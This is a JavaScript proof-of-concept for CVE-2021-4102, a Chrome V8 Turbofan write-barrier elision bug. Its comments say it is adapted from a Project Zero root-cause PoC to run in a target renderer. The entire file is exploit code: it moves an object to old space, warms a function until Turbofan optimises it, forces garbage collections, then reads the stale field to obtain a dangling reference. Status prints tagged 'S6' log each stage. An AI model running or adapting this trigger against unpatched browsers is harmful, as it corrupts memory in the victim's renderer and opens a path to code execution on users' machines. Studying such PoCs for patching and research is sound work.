// CVE-2021-4102 (Chrome/Turbofan write-barrier elision, bug introduced 2016,
// fixed in 96.0.4664.110) — adapted from the Project Zero RCA PoC.
// The RCA uses natives-syntax %PrepareFunctionForOptimization /
// %OptimizeFunctionOnNextCall; the receiver renderer only has
// --js-flags=--trace_gc, so the optimisation is driven by a hot loop instead.
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S6 ERR ' + m); return false; };

let mark_sweep = () => { try { new ArrayBuffer(2 ** 34); } catch (e) { print('S6 mark_sweep alloc err ' + e.name); } };
let scavenge = () => {
  let ref = new ArrayBuffer(16777216);
  ref = new ArrayBuffer(1);
  ref = new ArrayBuffer(1);
  ref = null;
};
function noop() {}

var o = { 'a': 5 };
o.a = 5;
mark_sweep();           // move o to OldSpace
print('S6 o in old space (mark_sweep done)');

var b;
function opt() {
  var a1;
  for (var i = 0; i < 2; i++) {
    b = i + -0;
    a1 = Math.abs(b);
    for (var j = 0; j < 2; j++) {}
    for (i = 0; i < 2; i++) {}
    o.a = Math.abs(a1);
    noop();
  }
}

for (var k = 0; k < 200000; k++) opt();
print('S6 opt warm done b=' + b);

scavenge();
mark_sweep();
print('S6 gc done');

var ret = o.a;
print('S6 ret typeof=' + typeof ret + ' val=' + ret);
try { print('S6 ret[0]=' + ret[0]); } catch (e) { print('S6 ret[0] threw ' + e.name); }
print('S6 done');
